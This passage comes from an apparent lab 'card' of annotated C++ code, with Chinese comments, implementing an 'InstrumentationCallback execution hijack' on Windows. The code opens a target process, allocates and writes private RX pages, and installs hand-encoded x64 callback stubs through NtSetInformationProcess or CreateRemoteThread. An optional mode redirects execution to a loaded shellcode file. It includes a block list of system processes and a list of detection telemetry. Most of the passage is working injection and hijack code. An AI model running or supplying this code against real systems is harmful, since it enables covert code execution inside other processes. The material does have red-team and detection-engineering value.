    // 偏移 32–35 = cmp byte ptr [rax+18h],0；36–37 = je rel8 (=4)；38–41 = mov r10,[rax+10h]。
    static const BYTE cond[10] = {
        0x80, 0x78, 0x18, 0x00, 0x74, 0x04, 0x4C, 0x8B, 0x50, 0x10
    };
    for (int i = 0; i < 10; ++i) if (b[32 + i] != cond[i]) return false;
    // 偏移 42–53 = 逆序恢复；54–57 = mov [rsp],r10；58 = ret；无 0F 05 与 E8 操作码位。
    static const BYTE tail[17] = {
        0x9D, 0x41, 0x5B, 0x41, 0x5A, 0x41, 0x59, 0x41, 0x58,
        0x5A, 0x59, 0x58, 0x4C, 0x89, 0x14, 0x24, 0xC3
    };
    for (int i = 0; i < 17; ++i) if (b[42 + i] != tail[i]) return false;
    static const size_t kOpcodeStarts[] = {0,1,2,3,5,7,9,11,12,22,26,30,32,36,38,42,43,45,47,49,51,52,53,54,58};
    for (size_t pos : kOpcodeStarts)
        if ((pos + 1 < b.size() && b[pos] == 0x0F && b[pos + 1] == 0x05) || b[pos] == 0xE8)
            return false;  // 禁止 syscall 与 call rel32，确保不会递归触发回调
    return true;
}
// runSelftest：离线核对配置 JSON、stub 编码与栈模拟，输出固定摘要；不调用任何目标进程接口。
int runSelftest(const Options& o) {
    emitLog(kLogInfo, "selftest.begin", 0, "read-only stub encoding and stack simulation");
    // 用示意控制块地址编码，验证机器码长度、opcode 与短跳转回填。
    const UINT64 ctrlAddr = 0x0000000100000000ULL;
    auto stub = buildCallbackStub(ctrlAddr);
    bool noSyscall = checkStubOpcodes(stub, ctrlAddr);
    auto setStub = buildSetThreadStub(0x0000000100001000ULL, 0x00007FF000001234ULL);
    bool setOk = setStub.size() == 40 && setStub[0] == 0x48 && setStub[28] == 0x48 &&
                 setStub[29] == 0xB8 && setStub[38] == 0xFF && setStub[39] == 0xE0;
    // 透传分支：WatchRip 不命中，R10 与所有易失寄存器原样保留，Hits 自增一次。
    FakeFrame f1; UINT64 hits1 = 0;
    UINT64 ret1 = simulateCallbackStub(f1, hits1, 0x7000, 0x9000, true);
    bool pass = hits1 == 1 && ret1 == 0x6666 && f1.rax == 0x1111 && f1.rcx == 0x2222 &&
                f1.rdx == 0x3333 && f1.r8 == 0x4444 && f1.r9 == 0x5555 &&
                f1.r10 == 0x6666 && f1.r11 == 0x7777 && f1.flags == 0x202;
    // 重定向分支：命中 WatchRip 且 Enabled=1 时 stackSlot=NextRip，其余寄存器不变。
    FakeFrame f2; f2.r10 = 0x7000; UINT64 hits2 = 0;
    UINT64 ret2 = simulateCallbackStub(f2, hits2, 0x7000, 0x9000, true);
    bool redir = hits2 == 1 && ret2 == 0x9000 && f2.r10 == 0x9000 &&
                 f2.rax == 0x1111 && f2.r11 == 0x7777 && f2.flags == 0x202;
    // 仅计数分支：Enabled=0 时不改写 R10，避免只观测却改动执行流。
    FakeFrame f3; f3.r10 = 0x7000; UINT64 hits3 = 0;
    bool countOnly = simulateCallbackStub(f3, hits3, 0x7000, 0x9000, false) == 0x7000;
    // 本地 JSON 语法核对：合法对象、重复键与非法数字分别命中预期分支。
    std::string good = "{\"target_pid\":1234,\"unknown\":[1,true,null],\"log_level\":\"INFO\"}";
    MiniJson j1(good); bool jsonParse = j1.parse() && j1.hasPid && j1.pid == 1234 && j1.hasLevel;
    MiniJson j2("{\"log_level\":\"INFO\",\"log_level\":\"WARN\"}"); bool dupRejected = !j2.parse() && j2.dupKey;
    MiniJson j3("{\"target_pid\":NaN}"); bool nanRejected = !j3.parse();
    if (!noSyscall || !setOk || !pass || !redir || !countOnly ||
        !jsonParse || !dupRejected || !nanRejected)
        throw CardError(3, "E_VERIFY", "selftest assertion failed");
    std::printf("selftest ok: stub_bytes=%zu control_bytes=32 no_syscall=1 no_call=1 "
                "stack_roundtrip=1 redirect_ok=1 set_stub_bytes=%zu json_parse=1 no_target_touch=1\n",
                stub.size(), setStub.size());
    emitLog(kLogInfo, "selftest.ok", 0, "offline stub encoding and stack simulation passed");
    (void)o; return 0;
}
```
条件：见卡头前提；本段只在本机内存中编码与模拟，不打开句柄、不分配目标内存、不读取 `<SHELLCODE_FILE>`；任一 opcode/模拟断言失败退出 3（`E_VERIFY`）。
检测/噪声：无独立进程或内存遥测；`selftest.ok` 只记阶段结果，摘要输出到 `stdout`，不含绝对地址或真实配置值。

### 8. NTSTATUS 映射、目标安全校验、句柄获取与载荷读取

本段把 `NtSetInformationProcess`/`NtQueryInformationProcess` 的 `NTSTATUS` 映射为 D02 退出码，对跨进程目标做 PID 黑名单、`IsProcessCritical`、系统映像名与 WOW64 检查，并读取可选的无害位置无关测试桩（`<SHELLCODE_FILE>`）。

```cpp
// InstrumentationCallback执行劫持.cpp 第 8/12 段：NTSTATUS 映射、目标校验、句柄与载荷读取
// statusToCardError：按 D02 第 5.1 节把 NTSTATUS 归到退出码 2/3/4 与对应短码。
CardError statusToCardError(NTSTATUS st, const char* action) {
    if (st == kNtAccessDenied) return CardError(4, "E_PERM", std::string(action) + ": " + ntStatusText(st));
    if (st == kNtInvalidParameter || st == kNtNotSupported)
        return CardError(3, "E_VERIFY", std::string(action) + ": " + ntStatusText(st));
    return CardError(2, "E_INTERNAL", std::string(action) + ": " + ntStatusText(st));
}
// validateTargetImage：拒绝系统关键进程与常见系统映像名，防止误伤非靶场进程。
void validateTargetImage(HANDLE proc) {
    BOOL critical = FALSE;
    if (IsProcessCritical(proc, &critical) && critical)
        throw CardError(1, "E_ARG", "target process is critical");
    wchar_t path[MAX_PATH]; DWORD len = MAX_PATH;
    if (!QueryFullProcessImageNameW(proc, 0, path, &len)) return;  // 查询失败由权限错误分支体现
    std::wstring name(path);
    size_t slash = name.find_last_of(L"\\/");
    if (slash != std::wstring::npos) name = name.substr(slash + 1);
    static const wchar_t* blocked[] = {
        L"system", L"registry", L"smss.exe", L"csrss.exe", L"wininit.exe",
        L"services.exe", L"lsass.exe", L"winlogon.exe", L"svchost.exe", L"explorer.exe"
    };
    for (const wchar_t* bad : blocked)
        if (_wcsicmp(name.c_str(), bad) == 0)
            throw CardError(1, "E_ARG", "system image name rejected");
}
// openTarget：自设模式返回当前进程伪句柄，跨进程/只读模式用最小权限打开自建靶进程。
HANDLE openTarget(const Options& o, bool& ownsHandle) {
    unsigned long self = GetCurrentProcessId();
    if (o.pid == 0 || o.pid == 4)
        throw CardError(1, "E_ARG", "target_pid must not be 0 or 4");
    if (!o.remoteMode && !o.inspectOnly) {
        // 自设模式只接受当前进程 PID，避免误把跨进程权限用于其它进程。
        if (o.pid != self) throw CardError(1, "E_ARG", "self mode requires target_pid == current pid");
        ownsHandle = false; return GetCurrentProcess();
    }
    DWORD access = o.inspectOnly ? PROCESS_QUERY_INFORMATION : kAccessMask;
    HANDLE h = OpenProcess(access, FALSE, o.pid);
    if (!h) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : e == ERROR_INVALID_PARAMETER ? 1 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" :
                        e == ERROR_INVALID_PARAMETER ? "E_NOT_FOUND" : "E_INTERNAL",
                        "OpenProcess failed: " + winErr(e));
    }
    ownsHandle = true;
    // 只对写模式校验系统映像名、关键进程与 WOW64，只读查询也做黑名单防止误查系统进程。
    validateTargetImage(h);
    if (!o.inspectOnly) {
        BOOL wow64 = FALSE;
        if (IsWow64Process(h, &wow64) && wow64)
            throw CardError(3, "E_VERIFY", "WOW64 target rejected: x64 stub required");
    }
    emitLog(kLogInfo, "target.checked", 0,
            "target validated: pid=" + std::to_string(o.pid) +
            " access=0x" + [](DWORD v) { char b[16]; std::snprintf(b, sizeof(b), "%X", v); return std::string(b); }(access));
    return h;
}
// readPayloadFile：读取 1 B–16 MiB 的无害测试桩，拒绝 MZ PE 文件并记录实际长度。
std::vector<BYTE> readPayloadFile(const std::string& path) {
    HANDLE h = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 1,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_NOT_FOUND",
                        "payload file unavailable: " + winErr(e));
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 1 || sz.QuadPart > kMaxPayloadBytes) {
        CloseHandle(h);
        throw CardError(1, "E_ARG", "payload size out of range 1 B..16 MiB");
    }
    std::vector<BYTE> data(static_cast<size_t>(sz.QuadPart));
    DWORD off = 0;
    // 分块读取至文件末尾，短读或失败即拒绝，避免把未初始化字节写入目标。
    while (off < data.size()) {
        size_t chunk = data.size() - off; if (chunk > 65536) chunk = 65536;
        DWORD got = 0;
        if (!ReadFile(h, data.data() + off, static_cast<DWORD>(chunk), &got, nullptr) || !got) {
            DWORD e = GetLastError(); CloseHandle(h);
            throw CardError(2, "E_INTERNAL", "ReadFile(payload) failed: " + winErr(e));
        }
        off += got;
    }
    CloseHandle(h);
    // 位置无关测试桩不能以 MZ 开头，否则会被误认作 PE 映像而非纯字节桩。
    if (data[0] == 'M' && data[1] == 'Z')
        throw CardError(1, "E_ARG", "PE image is not accepted as redirect stub");
    emitLog(kLogInfo, "payload.loaded", 0, "test stub read from local file",
            static_cast<long long>(data.size()));
    return data;
}
```
条件：见卡头前提；跨进程另需 `--lab-owned` 且目标非系统/关键/保护进程；`<SHELLCODE_FILE>` 只在 `--redirect` 且未提供 `--next-rip` 时读取，大小 1 B–16 MiB。
检测/噪声：`OpenProcess` 句柄申请可被 Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `0x47A` 或只读 `0x400`）与 ETW-TI `NtOpenProcess` 记录；`IsProcessCritical`/`QueryFullProcessImageNameW` 为只读查询；`payload.loaded` 仅记字节长度。

### 9. 私有页布局、写入回读校验与保护切换

本段在目标内一次性分配连续私有页：页 0 存回调 stub 并降权为 RX，页 1 存 RW 控制块与远线程参数块，可选页 2 存测试桩并降权为 RX，可选页 3 存远线程设置 stub。所有写入都做 `ReadProcessMemory` 回读校验，拒绝短写与内容不符。

```cpp
// InstrumentationCallback执行劫持.cpp 第 9/12 段：私有页布局、写入回读与保护切换
// RemoteRegion：集中持有目标私有页基址与页指针，析构或 release 时一次 VirtualFreeEx 回收。
struct RemoteRegion {
    HANDLE proc = nullptr;
    PVOID base = nullptr;
    SIZE_T total = 0, pageSize = 4096;
    int pages = 0;
    PVOID stubPage = nullptr, ctrlPage = nullptr, payloadPage = nullptr, setStubPage = nullptr;
    bool setStubReady = false;
    void release() {
        if (base && proc) VirtualFreeEx(proc, base, 0, MEM_RELEASE);
        base = nullptr; stubPage = ctrlPage = payloadPage = setStubPage = nullptr;
        setStubReady = false;
    }
    ~RemoteRegion() { release(); }
};
// writeAndVerify：WriteProcessMemory 后立刻 ReadProcessMemory 逐字节回读，拒绝短写或校验不符。
void writeAndVerify(HANDLE proc, PVOID dst, const void* src, SIZE_T n, const char* what) {
    SIZE_T written = 0;
    if (!WriteProcessMemory(proc, dst, src, n, &written) || written != n)
        throw CardError(2, "E_INTERNAL", std::string("WriteProcessMemory(") + what + ") failed");
    std::vector<BYTE> back(n);
    SIZE_T got = 0;
    if (!ReadProcessMemory(proc, dst, back.data(), n, &got) || got != n ||
        std::memcmp(back.data(), src, n) != 0)
        throw CardError(3, "E_VERIFY", std::string("readback mismatch after write: ") + what);
}
// protectPage：把目标单页改为新保护值并核对旧保护非空；权限拒绝归 E_PERM(4)。
void protectPage(HANDLE proc, PVOID page, SIZE_T pageSize, DWORD protect) {
    DWORD old = 0;
    if (!VirtualProtectEx(proc, page, pageSize, protect, &old)) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "VirtualProtectEx failed: " + winErr(e));
    }
}
// allocateRemoteRegion：分配 2–4 个连续私有页，写入 stub/控制块/可选测试桩并降权为 RX。
void allocateRemoteRegion(HANDLE proc, Options& o, const std::vector<BYTE>& payload,
                          bool viaThread, DWORD pageSize, RemoteRegion& r) {
    r.proc = proc; r.pageSize = pageSize;
    // 页 0=回调 stub(RX)、页 1=控制块(RW)，按需追加页 2=测试桩(RX)、页 3=远线程 stub(RX)。
    r.pages = 2 + (payload.empty() ? 0 : 1) + (viaThread ? 1 : 0);
    r.total = static_cast<SIZE_T>(r.pages) * pageSize;
    r.base = VirtualAllocEx(proc, nullptr, r.total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!r.base) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "VirtualAllocEx failed: " + winErr(e));
    }
    r.stubPage = r.base;
    r.ctrlPage = static_cast<BYTE*>(r.base) + pageSize;
    if (!payload.empty()) r.payloadPage = static_cast<BYTE*>(r.base) + 2 * pageSize;
    if (viaThread) r.setStubPage = static_cast<BYTE*>(r.base) + (r.pages - 1) * pageSize;
    // 先写入控制块（此时全页 RW），因为 stub 编码需要控制块在本进程地址空间中的绝对地址。
    ControlBlock ctrl = buildControlBlock(o);
    writeAndVerify(proc, r.ctrlPage, &ctrl, sizeof(ctrl), "ControlBlock");
    // 远线程设置路径在控制块偏移 64 预留 16 字节信息结构槽位，与 Hits 字段同页但不同偏移。
    if (viaThread) {
        ProcessInstrumentationCallbackInfo zero{};
        writeAndVerify(proc, static_cast<BYTE*>(r.ctrlPage) + 64, &zero, sizeof(zero), "remote info slot");
    }
    // 用真实控制块地址编码回调 stub 并写入页 0，随后立刻降权为 RX 并刷新指令缓存。
    std::vector<BYTE> stub = buildCallbackStub(reinterpret_cast<UINT64>(r.ctrlPage));
    if (stub.size() > kMaxStubBytes) throw CardError(3, "E_VERIFY", "stub too large for one page");
    writeAndVerify(proc, r.stubPage, stub.data(), stub.size(), "callback stub");
    protectPage(proc, r.stubPage, pageSize, PAGE_EXECUTE_READ);
    FlushInstructionCache(proc, r.stubPage, stub.size());
    // 测试桩写入页 2 并降权为 RX；未显式给 --next-rip 时把入口设为该页基址。
    if (!payload.empty()) {
        if (payload.size() > pageSize)
            throw CardError(1, "E_ARG", "redirect stub exceeds one page");
        writeAndVerify(proc, r.payloadPage, payload.data(), payload.size(), "test stub");
        protectPage(proc, r.payloadPage, pageSize, PAGE_EXECUTE_READ);
        FlushInstructionCache(proc, r.payloadPage, payload.size());
        if (o.nextRip == 0) o.nextRip = reinterpret_cast<UINT64>(r.payloadPage);
    }
    emitLog(kLogInfo, "region.allocated", 0,
            "private pages allocated: pages=" + std::to_string(r.pages),
            static_cast<long long>(r.total));
    emitLog(kLogInfo, "stub.written", 0, "callback stub written and protected RX",
            static_cast<long long>(stub.size()));
}
```
条件：见卡头前提；目标应有 2–4 页可提交的 `MEM_PRIVATE` 空间且允许 `PAGE_EXECUTE_READ`；ACG/强制签名或私页回调限制可能使 `VirtualAllocEx`/`VirtualProtectEx` 或后续设置失败，按实际 `NTSTATUS`/Win32 错误退出，不做绕过。
检测/噪声：`VirtualAllocEx` + `WriteProcessMemory` + `VirtualProtectEx(RW→RX)` 产生 ETW-TI `NtAllocateVirtualMemory`/`NtWriteVirtualMemory`/`NtProtectVirtualMemory`，目标出现无模块对应的私有 RX 页；跨进程时 Sysmon 10 记录 `GrantedAccess` 含 `0x28`（`VM_WRITE|VM_OPERATION`），无 Sysmon 7（ImageLoad）。

### 10. 设置、查询与清除回调（外部直调与远线程两条路径）

本段用 `NtSetInformationProcess(hProc, 0x28, &info, 16)` 启用或置空回调，并提供远线程路径：把信息结构写进目标 RW 页，由目标内 40 字节 stub 以标准 x64 ABI 调用目标自身 `ntdll!NtSetInformationProcess`，线程退出码直接回传 `NTSTATUS`。

```cpp
// InstrumentationCallback执行劫持.cpp 第 10/12 段：设置、查询与清除回调
// applyCallback：clear=false 安装 stub，clear=true 用全零结构置空；返回 NTSTATUS。
// 输入 viaThread=false 走外部直调，viaThread=true 走目标内远线程调用目标 ntdll 导出。
NTSTATUS applyCallback(HANDLE proc, const NtdllExports& local, RemoteRegion& region,
                       UINT64 targetNtSetInfo, bool viaThread, bool clear) {
    // 信息类 0x28 的 16 字节结构：Version/Reserved 固定 0，Callback 为 stub 或 NULL。
    ProcessInstrumentationCallbackInfo info{};
    info.Version = 0; info.Reserved = 0;
    info.Callback = clear ? nullptr : region.stubPage;
    if (!viaThread) {
        // 外部进程直调：调用方句柄须含 PROCESS_SET_INFORMATION(0x40)。
        return local.setInfo(proc, kProcessInstrumentationCallback, &info, sizeof(info));
    }
    // 远线程路径先把 16 字节信息结构写入目标 RW 控制块偏移 64。
    writeAndVerify(proc, static_cast<BYTE*>(region.ctrlPage) + 64, &info, sizeof(info), "remote info");
    if (!region.setStubReady) {
        // 首次使用时写远线程 stub 并降权 RX；清除时复用已就绪页，避免对 RX 页再次写入。
        std::vector<BYTE> stub = buildSetThreadStub(
            reinterpret_cast<UINT64>(static_cast<BYTE*>(region.ctrlPage) + 64), targetNtSetInfo);
        if (stub.size() > kMaxStubBytes)
            throw CardError(3, "E_VERIFY", "set-thread stub too large");
        writeAndVerify(proc, region.setStubPage, stub.data(), stub.size(), "set-thread stub");
        protectPage(proc, region.setStubPage, region.pageSize, PAGE_EXECUTE_READ);
        FlushInstructionCache(proc, region.setStubPage, stub.size());
        region.setStubReady = true;
    }
    // CreateRemoteThread 以远线程 stub 为入口，无 lpParameter；stub 内部补齐 4 个参数。
    HANDLE thread = CreateRemoteThread(proc, nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(region.setStubPage), nullptr, 0, nullptr);
    if (!thread) {
        DWORD e = GetLastError();
        throw CardError(e == ERROR_ACCESS_DENIED ? 4 : 2,
                        e == ERROR_ACCESS_DENIED ? "E_PERM" : "E_INTERNAL",
                        "CreateRemoteThread failed: " + winErr(e));
    }
    // 等待 5 秒；超时后先关闭线程句柄，避免句柄泄漏。
    if (WaitForSingleObject(thread, 5000) != WAIT_OBJECT_0) {
        CloseHandle(thread);
        throw CardError(2, "E_TIMEOUT", "remote set-thread wait timed out");
    }
    DWORD code = 0;
    if (!GetExitCodeThread(thread, &code)) {
        DWORD e = GetLastError(); CloseHandle(thread);
        throw CardError(2, "E_INTERNAL", "GetExitCodeThread failed: " + winErr(e));
    }
    CloseHandle(thread);
    // 远线程 stub 以 jmp rax 尾调用 NtSetInformationProcess，线程退出码即 NTSTATUS。
    return static_cast<NTSTATUS>(static_cast<long>(code));
}
// queryCallback：只读调用 NtQueryInformationProcess(0x28) 读取当前回调，输出结构与返回长度。
NTSTATUS queryCallback(HANDLE proc, const NtdllExports& local,
                       ProcessInstrumentationCallbackInfo& info, ULONG& retLen) {
    info = {}; retLen = 0;
    NTSTATUS st = local.queryInfo(proc, kProcessInstrumentationCallback, &info, sizeof(info), &retLen);
    emitLog(kLogDebug, "callback.queried", st == kNtSuccess ? 0 : 2,
            std::string("query: ") + ntStatusText(st) +
            " installed=" + (st == kNtSuccess && info.Callback ? "1" : "0") +
            " ret_len=" + std::to_string(retLen));
    return st;
}
```
条件：见卡头前提；外部直调另需 `PROCESS_SET_INFORMATION`，远线程路径另需句柄含 `PROCESS_CREATE_THREAD`（本卡 `kAccessMask=0x047A` 已包含）与已解析的目标 `ntdll` 导出；`STATUS_ACCESS_DENIED` 退出 4，`STATUS_INVALID_PARAMETER`/`STATUS_NOT_SUPPORTED` 退出 3，远线程等待超时退出 2。
检测/噪声：外部直调 `NtSetInformationProcess(0x28)` 属内核/EDR 遥测（信息类设置与回调地址落在私有内存），通常不产生 Sysmon 独立事件；远线程路径产生 Sysmon 8（`CreateRemoteThread`，起始地址为非模块私有页）、Sysmon 10（`ProcessAccess` 含 `PROCESS_CREATE_THREAD` 0x2）与 ETW-TI `NtCreateThreadEx`。

### 11. 命中统计观测与异常清理守卫

本段通过控制块原子计数观测每次内核→用户返回的回调触发：主动执行若干次 `NtQuerySystemTime` 系统调用并读取 `Hits` 增量；`RunGuard` 在异常路径强制置空回调、释放私有页并关闭自有句柄。

```cpp
// InstrumentationCallback执行劫持.cpp 第 11/12 段：命中统计观测与异常清理守卫
// readHits：从 RW 控制块 +0x00 读取由 stub 原子自增的命中计数。
UINT64 readHits(HANDLE proc, PVOID ctrlPage) {
    ControlBlock c{}; SIZE_T got = 0;
    if (!ReadProcessMemory(proc, ctrlPage, &c, sizeof(c), &got) || got != sizeof(c))
        throw CardError(2, "E_INTERNAL", "ReadProcessMemory(ControlBlock) failed");
    return c.Hits;
}
// observeHits：主动触发 count 次无害 NtQuerySystemTime 调用，记录控制块命中增量。
// NtQuerySystemTime 每次经 syscall 返回用户态，正常时均应进入回调；后台线程也会使 Hits 增加。
UINT64 observeHits(HANDLE proc, const NtdllExports& local, PVOID ctrlPage, unsigned long long count) {
    UINT64 before = readHits(proc, ctrlPage);
    LARGE_INTEGER now{};
    for (unsigned long long i = 0; i < count; ++i) {
        NTSTATUS st = local.queryTime(&now);
        if (st != kNtSuccess)
            throw CardError(2, "E_INTERNAL", "NtQuerySystemTime failed: " + ntStatusText(st));
    }
    UINT64 after = readHits(proc, ctrlPage);
    emitLog(kLogInfo, "observe.hits", 0,
            "callback hit delta observed: delta=" + std::to_string(after - before) +
            " syscalls=" + std::to_string(count),
            nullptr, static_cast<long long>(count));
    return after - before;
}
// RunGuard：异常与提前退出路径的 RAII 守卫；析构时置空回调、释放私有页并关闭自有句柄。
struct RunGuard {
    HANDLE proc = nullptr; bool ownsProc = false; bool active = false; bool dismissed = false;
    RemoteRegion* region = nullptr; const NtdllExports* local = nullptr;
    UINT64 targetNtSetInfo = 0; bool viaThread = false;
    ~RunGuard() {
        if (dismissed || !active || !region || !local) return;
        // 析构不得抛异常：清理失败仅记 WARN，由靶场结束进程或恢复快照兜底。
        try {
            NTSTATUS st = applyCallback(proc, *local, *region, targetNtSetInfo, viaThread, true);
            emitLog(st == kNtSuccess ? kLogInfo : kLogWarn, "rollback.forced",
                    st == kNtSuccess ? 0 : 2, "guard cleared callback: " + ntStatusText(st));
        } catch (const std::exception& e) {
            emitLog(kLogWarn, "rollback.forced", 2, "guard cleanup failed", e.what());
        } catch (...) {
            emitLog(kLogWarn, "rollback.forced", 2, "guard cleanup failed: unknown exception");
        }
        region->release();
        if (ownsProc && proc) CloseHandle(proc);
    }
};
```
条件：见卡头前提；`observeHits` 依赖回调已成功安装且控制块页可读；`RunGuard` 需在 `allocateRemoteRegion` 成功之后构造（覆盖设置、查询、观测全阶段）。
检测/噪声：`NtQuerySystemTime` 与 `ReadProcessMemory` 不产生 Sysmon 独立事件，但会持续触发回调（可被内核/EDR 观测到高频返回路径转至私有 RX 页）；`rollback.forced` 只记清理结果与 `NTSTATUS`，不含地址。

### 12. 主流程编排与 main 异常兜底

本段串联四层配置、只读自检/只读查询、私有页准备、回调设置与回读、命中观测、置空清理，并由 `main` 统一输出 D02 `fatal` 日志与 0–4 退出码。

```cpp
// InstrumentationCallback执行劫持.cpp 第 12/12 段：主流程编排与 main 异常兜底
// printUsage：打印本卡选项与边界，不输出任何真实主机或地址。
void printUsage() {
    std::printf(
        "InstrumentationCallback execution hijack (R-C2X-154, isolated lab only)\n"
        "  --selftest                 offline stub encoding and stack simulation\n"
        "  --inspect-only             read-only NtQueryInformationProcess(0x28) on <TARGET_PID>\n"
        "  --remote --lab-owned       cross-process setup on <TARGET_PID>\n"
        "  --via-remote-thread        set callback from a thread inside target\n"
        "  --redirect --watch-rip 0xHEX [--next-rip 0xHEX | --shellcode PATH]\n"
        "  --config PATH --pid PID --shellcode PATH --log-level LEVEL\n"
        "  --help                     show this text\n");
}
// run：整卡主流程；返回 0 表示成功，失败以 CardError 抛出由 main 统一记日志。
int run(int argc, char** argv) {
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    Options o = parseArgs(argc, argv);
    if (o.help) { printUsage(); return 0; }
    std::string unknown; loadConfig(o, unknown);
    if (o.selftest) return runSelftest(o);
    if (si.dwPageSize != 4096)
        throw CardError(3, "E_VERIFY", "page size must be 4096 for control block layout");
    if (o.redirect && o.nextRip == 0 && !o.hasShellcode)
        throw CardError(1, "E_ARG", "--redirect requires --next-rip or --shellcode");
    NtdllExports local = resolveLocalNtdllExports();
    bool ownsProc = false;
    HANDLE proc = openTarget(o, ownsProc);
    // 只读观测分支：只查询信息类 0x28，不分配、不写入、不设置回调。
    if (o.inspectOnly) {
        ProcessInstrumentationCallbackInfo info{}; ULONG retLen = 0;
        NTSTATUS st = queryCallback(proc, local, info, retLen);
        if (st != kNtSuccess) throw statusToCardError(st, "NtQueryInformationProcess");
        emitLog(kLogInfo, "inspect.ok", 0,
                std::string("callback installed=") + (info.Callback ? "1" : "0") +
                " version=" + std::to_string(info.Version) + " ret_len=" + std::to_string(retLen));
        if (ownsProc) CloseHandle(proc);
        return 0;
    }
    // 仅重定向模式读取测试桩；远线程模式解析目标 ntdll 导出地址。
    std::vector<BYTE> payload = (o.redirect && o.hasShellcode) ?
        readPayloadFile(o.shellcodeFile) : std::vector<BYTE>{};
    UINT64 targetNtSetInfo = 0;
    if (o.viaRemoteThread) targetNtSetInfo = resolveTargetNtSetInfo(o.pid, local);
    RemoteRegion region;
    allocateRemoteRegion(proc, o, payload, o.viaRemoteThread, si.dwPageSize, region);
    // 守卫在私有页分配成功后构造，覆盖设置、回读与观测全部阶段。
    RunGuard guard; guard.proc = proc; guard.ownsProc = ownsProc; guard.region = &region;
    guard.local = &local; guard.targetNtSetInfo = targetNtSetInfo;
    guard.viaThread = o.viaRemoteThread; guard.active = true;
    NTSTATUS st = applyCallback(proc, local, region, targetNtSetInfo, o.viaRemoteThread, false);
    if (st != kNtSuccess) throw statusToCardError(st, "NtSetInformationProcess");
    emitLog(kLogInfo, "callback.set", 0,
            "ProcessInstrumentationCallback installed: class=0x28 version=0 via=" +
            std::string(o.viaRemoteThread ? "remote-thread" : "direct"));
    // 回读核对：确认信息类返回的 Callback 与刚写入的 stub 页一致。
    ProcessInstrumentationCallbackInfo cur{}; ULONG retLen = 0;
    st = queryCallback(proc, local, cur, retLen);
    if (st != kNtSuccess) throw statusToCardError(st, "NtQueryInformationProcess");
    if (reinterpret_cast<UINT64>(cur.Callback) != reinterpret_cast<UINT64>(region.stubPage))
        throw CardError(3, "E_VERIFY", "callback readback mismatch");
    emitLog(kLogInfo, "callback.query", 0, "callback readback matches installed stub");
    observeHits(proc, local, region.ctrlPage, 64);
    // 正常清理：全零结构置空回调并释放私有页；成功后再豁免守卫，避免重复清理。
    st = applyCallback(proc, local, region, targetNtSetInfo, o.viaRemoteThread, true);
    if (st != kNtSuccess) throw statusToCardError(st, "NtSetInformationProcess(clear)");
    emitLog(kLogInfo, "callback.clear", 0, "ProcessInstrumentationCallback cleared: " + ntStatusText(st));
    region.release();
    if (ownsProc) CloseHandle(proc);
    guard.dismissed = true;
    emitLog(kLogInfo, "run.ok", 0, "callback demo finished; private pages released");
    return 0;
}
}  // namespace
// main：程序入口；按 D02 第 5.1 节分层捕获异常，统一输出 fatal 并返回退出码 0–4。
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const CardError& e) {
        // 受控错误原样透传退出码与「短码: 原因」。
        emitLog(kLogError, "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {
        // 未预期标准异常归 E_INTERNAL(2)，守卫已在栈展开时执行强制清理。
        emitLog(kLogError, "fatal", 2, "aborted: unexpected exception", e.what());
        return 2;
    } catch (...) {
        // 未知异常不泄漏内容，同样由守卫兜底清理。
        emitLog(kLogError, "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；默认自设模式无需 `--pid`，跨进程与只读模式须显式给 `<TARGET_PID>`；`--redirect` 须显式 `--lab-owned` 且给 `--watch-rip`，下一跳由 `--next-rip` 或 `<SHELLCODE_FILE>` 提供。
检测/噪声：成功路径依次出现 `region.allocated`、`stub.written`、`callback.set`、`callback.query`、`observe.hits`、`callback.clear`、`run.ok`；`fatal` 只记短码与简短原因，不含绝对地址、载荷字节或凭据。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法并退出，不解析配置、不触碰进程 | 0 | `E_OK` |
| `--selftest` | 四层配置合并、回调 stub 59 字节 opcode 与 `syscall`/`call` 禁止检查、远线程 stub 40 字节核对、透传/重定向/仅计数栈模拟与 JSON 解析断言；`stdout` 输出 `selftest ok: ... no_target_touch=1` | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `--inspect-only` | 仅 `OpenProcess(PROCESS_QUERY_INFORMATION)` + `NtQueryInformationProcess(0x28)` 查询当前回调并关闭句柄；不分配、不写入 | 0 | `E_OK`（`inspect.ok`） |
| 默认自设模式 | 当前进程内分配 2 页私有内存（页 0 RX stub、页 1 RW 控制块）→ `NtSetInformationProcess(0x28)` → 回读一致 → 64 次 `NtQuerySystemTime` 观测命中增量 → 置空回调并 `VirtualFreeEx` | 0 | `E_OK`（`callback.set`/`callback.query`/`observe.hits`/`callback.clear`/`run.ok`） |
| `--remote --lab-owned` | 用 `0x047A` 打开自建靶进程，完整跨进程分配/写入/设置/回读/观测/清理；命中增量来自目标进程全部线程的 syscall 返回 | 0 | `E_OK`（`target.checked`/`callback.set`/`run.ok`） |
